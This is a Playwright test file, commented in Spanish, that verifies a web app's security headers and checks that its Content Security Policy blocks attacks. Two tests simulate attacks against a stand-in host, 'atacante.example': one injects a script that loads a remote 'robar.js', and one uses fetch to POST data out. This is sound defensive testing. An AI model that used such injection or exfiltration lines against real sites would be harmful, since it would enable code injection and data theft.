import { expect, test, type Page } from '@playwright/test';

/** Junta las violaciones de CSP que el navegador reporte mientras se usa la página. */
async function vigilarCsp(page: Page) {
    const violaciones: string[] = [];
    await page.exposeFunction('reportarViolacionCsp', (texto: string) => violaciones.push(texto));
    await page.addInitScript(() => {
        document.addEventListener('securitypolicyviolation', (e) => {
            (
                window as unknown as { reportarViolacionCsp: (t: string) => void }
            ).reportarViolacionCsp(
                // Con el archivo y la línea, una violación dice QUIÉN la causó, no solo qué se bloqueó.
                `${e.violatedDirective} bloqueó ${e.blockedURI || '(en línea)'} en ${e.sourceFile || '?'}:${e.lineNumber}`,
            );
        });
    });
    return violaciones;
}

test.describe('cabeceras de seguridad', () => {
    test('toda página responde con la CSP y las demás cabeceras', async ({ page }) => {
        const respuesta = await page.goto('/');
        const cabeceras = respuesta?.headers() ?? {};
        const csp = cabeceras['content-security-policy'] ?? '';

        expect(csp).toContain("default-src 'self'");
        expect(csp).toContain("frame-ancestors 'none'");
        expect(csp).toContain("object-src 'none'");
        expect(csp).toMatch(/connect-src 'self' http:\/\/localhost:3000/);
        expect(cabeceras['x-content-type-options']).toBe('nosniff');
        expect(cabeceras['referrer-policy']).toBe('strict-origin-when-cross-origin');
        expect(cabeceras['x-powered-by']).toBeUndefined();
    });

    test('la app funciona sin que la CSP bloquee nada propio', async ({ page }) => {
        const violaciones = await vigilarCsp(page);

        await page.goto('/');
        await expect(page.getByRole('article').first()).toBeVisible();
        await page.getByRole('article').first().getByRole('heading').getByRole('link').click();
        // Se espera la URL del libro (una condición), no "que el título cambie": así el fallo,
        // si lo hay, dice exactamente qué no pasó.
        await expect(page).toHaveURL(/\/libros\/\d+$/);
        await expect(page.getByRole('heading', { level: 1 })).not.toHaveText('Catálogo');
        await page.goto('/login');
        await expect(page.getByRole('heading', { level: 1, name: 'Iniciar sesión' })).toBeVisible();

        expect(violaciones).toEqual([]);
    });

    test('bloquea un script de otro dominio (lo que haría un XSS)', async ({ page }) => {
        const violaciones = await vigilarCsp(page);
        await page.goto('/');

        // Simula un HTML inyectado que intenta cargar código de un atacante.
        await page.evaluate(() => {
            const script = document.createElement('script');
            script.src = 'https://atacante.example/robar.js';
            document.head.append(script);
        });

        await expect
            .poll(() => violaciones)
            .toContainEqual(expect.stringContaining('atacante.example'));
    });

    test('bloquea enviar datos a otro servidor con fetch', async ({ page }) => {
        const violaciones = await vigilarCsp(page);
        await page.goto('/');

        // Que el fetch falle no prueba nada (el dominio no existe). La prueba es el evento de
        // violación: el navegador lo frenó por la CSP, antes de salir a la red.
        await page.evaluate(() =>
            fetch('https://atacante.example/recibir', { method: 'POST', body: 'datos' }).catch(
                () => {},
            ),
        );

        await expect
            .poll(() => violaciones)
            .toContainEqual(expect.stringMatching(/connect-src.*atacante\.example/));
    });
});
